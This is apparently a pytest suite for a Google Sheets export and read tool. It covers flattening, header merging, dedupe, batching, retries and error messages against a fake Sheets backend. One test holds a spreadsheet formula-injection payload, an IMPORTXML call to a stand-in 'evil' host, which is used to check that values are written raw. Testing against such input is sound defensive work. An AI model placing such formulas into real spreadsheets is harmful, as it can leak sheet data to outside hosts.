import asyncio

import httpx
import pytest

from src.core import Options, export, read_sheet
from src.sheets import SheetsClient, SheetsError, col_letter, parse_service_account, parse_spreadsheet
from src.transform import flatten, to_cell
from tests.fake_sheets import SA, SID, FakeSheets


async def _nosleep(_):
    return None


def run(coro):
    return asyncio.run(coro)


def client(fake):
    return httpx.AsyncClient(transport=httpx.MockTransport(fake.handler))


async def do_export(fake, items, **kw):
    charged = []

    async def charge(n):
        charged.append(n)
    allowed = kw.pop('allowed', None)
    async with client(fake) as hc:
        sh = SheetsClient(SA, hc, sleep=_nosleep)
        res = await export(sh, Options(spreadsheet_id=SID, **kw), items, lambda m: None, charge, allowed)
    return res, charged, sh


ITEMS = [{'id': 1, 'title': 'A', 'company': {'name': 'X', 'size': 10}, 'tags': ['a', 'b']},
         {'id': 2, 'title': 'B', 'company': {'name': 'Y'}, 'tags': [], 'extra': True}]


def test_flatten_modes():
    assert flatten({'a': {'b': 1}, 't': ['x', 'y']}) == {'a.b': 1, 't': 'x, y'}
    assert flatten({'t': [{'k': 1}]}) == {'t': '[{"k": 1}]'}
    assert flatten({'t': ['x', {'k': 1}]}, array_mode='expand') == {'t.0': 'x', 't.1.k': 1}
    assert flatten({'a': {'b': 1}}, sep='_') == {'a_b': 1}
    assert to_cell(None) == '' and to_cell(True) is True and len(to_cell('x' * 60000)) <= 50000


def test_parse_inputs():
    assert parse_spreadsheet(f'https://docs.google.com/spreadsheets/d/{SID}/edit#gid=123') == (SID, 123)
    assert parse_spreadsheet(SID) == (SID, None)
    with pytest.raises(SheetsError):
        parse_spreadsheet('not a sheet')
    with pytest.raises(SheetsError, match='not valid JSON'):
        parse_service_account('{bad')
    with pytest.raises(SheetsError, match='service account key'):
        parse_service_account('{"type": "authorized_user"}')
    assert col_letter(1) == 'A' and col_letter(27) == 'AA' and col_letter(703) == 'AAA'


def test_append_to_empty_writes_header_and_flattens():
    f = FakeSheets()
    res, charged, _ = run(do_export(f, ITEMS))
    data = f.tabs['Sheet1']['data']
    assert data[0] == ['id', 'title', 'company.name', 'company.size', 'tags', 'extra']
    assert data[1] == [1, 'A', 'X', 10, 'a, b']
    assert data[2] == [2, 'B', 'Y', '', '', True]
    assert res.rows_written == 2 and sum(charged) == 2


def test_append_keeps_existing_header_order_and_adds_new_columns():
    f = FakeSheets()
    f.tabs['Sheet1']['data'] = [['title', 'id'], ['Old', 0]]
    res, _, _ = run(do_export(f, [{'id': 5, 'title': 'N', 'new': 'z'}]))
    data = f.tabs['Sheet1']['data']
    assert data[0] == ['title', 'id', 'new'] and data[2] == ['N', 5, 'z'] and res.columns_added == ['new']


def test_dedupe_against_sheet_and_within_batch():
    f = FakeSheets()
    f.tabs['Sheet1']['data'] = [['id', 'title'], [1.0, 'A']]
    items = [{'id': 1, 'title': 'A'}, {'id': 2, 'title': 'B'}, {'id': 2, 'title': 'B again'}, {'id': 3}]
    res, charged, _ = run(do_export(f, items, dedupe_by=['id']))
    assert [r[0] for r in f.tabs['Sheet1']['data'][1:]] == [1.0, 2, 3]
    assert res.rows_written == 2 and res.rows_skipped_duplicates == 2 and sum(charged) == 2


def test_dedupe_unknown_column_errors():
    with pytest.raises(SheetsError, match='dedupeBy'):
        run(do_export(FakeSheets(), ITEMS, dedupe_by=['nope']))


def test_replace_clears_and_column_selection_order():
    f = FakeSheets()
    f.tabs['Sheet1']['data'] = [['x'], ['old1'], ['old2'], ['old3']]
    run(do_export(f, ITEMS, mode='replace', columns=['title', 'id']))
    assert f.tabs['Sheet1']['data'] == [['title', 'id'], ['A', 1], ['B', 2]]


def test_exclude_columns_and_new_tab_and_wide_grid():
    f = FakeSheets()
    wide = [{f'c{i}': i for i in range(40)}]
    res, _, _ = run(do_export(f, wide, sheet_name='Jobs', exclude_columns=['c0']))
    t = f.tabs['Jobs']
    assert t['data'][0][0] == 'c1' and len(t['data'][0]) == 39 and res.sheet_name == 'Jobs'


def test_batching_and_retry_on_429_and_500():
    f = FakeSheets()
    items = [{'n': i} for i in range(4500)]
    f.fail_next = [429, 503]
    res, charged, sh = run(do_export(f, items, batch_rows=2000))
    assert res.rows_written == 4500 and charged == [2000, 2000, 500]
    assert len(f.tabs['Sheet1']['data']) == 4501 and sh.retries == 2


def test_gives_up_after_max_retries():
    f = FakeSheets()
    f.fail_next = [500] * 20
    with pytest.raises(SheetsError, match='500'):
        run(do_export(f, ITEMS))


def test_not_shared_message_names_service_account():
    with pytest.raises(SheetsError, match=r'Share the sheet with bot@test.iam.gserviceaccount.com as Editor'):
        run(do_export(FakeSheets(shared=False), ITEMS))


def test_api_disabled_message():
    f = FakeSheets(); f.api_disabled = True
    with pytest.raises(SheetsError, match='Sheets API is not enabled'):
        run(do_export(f, ITEMS))


def test_bad_key_message():
    f = FakeSheets(); f.valid_key = False
    with pytest.raises(SheetsError, match='rejected the service account key'):
        run(do_export(f, ITEMS))


def test_charge_limit_and_max_rows():
    f = FakeSheets()
    res, charged, _ = run(do_export(f, [{'n': i} for i in range(10)], allowed=4))
    assert res.rows_written == 4 and res.rows_skipped_limit == 6 and sum(charged) == 4
    f2 = FakeSheets()
    res2, _, _ = run(do_export(f2, [{'n': i} for i in range(10)], max_rows=3))
    assert res2.rows_written == 3


def test_formula_injection_is_raw():
    f = FakeSheets()
    run(do_export(f, [{'v': '=IMPORTXML("http://evil")'}]))
    assert any('valueInputOption=RAW' in u for m, u in f.calls if ':append' in u)


def test_read_mode():
    f = FakeSheets()
    f.tabs['Sheet1']['data'] = [['id', 'name'], [1, 'a'], ['', ''], [2, 'b', 'extra']]

    async def go():
        async with client(f) as hc:
            sh = SheetsClient(SA, hc, sleep=_nosleep)
            return await read_sheet(sh, Options(spreadsheet_id=SID, mode='read'), lambda m: None)
    res, items = run(go())
    assert items == [{'id': 1, 'name': 'a'}, {'id': 2, 'name': 'b', 'column3': 'extra'}] and res.rows_read == 2


def test_read_missing_tab_lists_tabs():
    f = FakeSheets(tabs=('Data', 'Other'))

    async def go():
        async with client(f) as hc:
            sh = SheetsClient(SA, hc, sleep=_nosleep)
            return await read_sheet(sh, Options(spreadsheet_id=SID, mode='read', sheet_name='Nope'), lambda m: None)
    with pytest.raises(SheetsError, match='Data, Other'):
        run(go())


def test_error_kinds_decide_failed_vs_soft():
    with pytest.raises(SheetsError) as e:
        parse_spreadsheet('not a sheet')
    assert e.value.kind == 'user'
    with pytest.raises(SheetsError) as e:
        parse_service_account('{bad')
    assert e.value.kind == 'key'
    f = FakeSheets()
    f.fail_next = [500] * 20
    with pytest.raises(SheetsError) as e:
        run(do_export(f, ITEMS))
    assert e.value.kind == 'system'
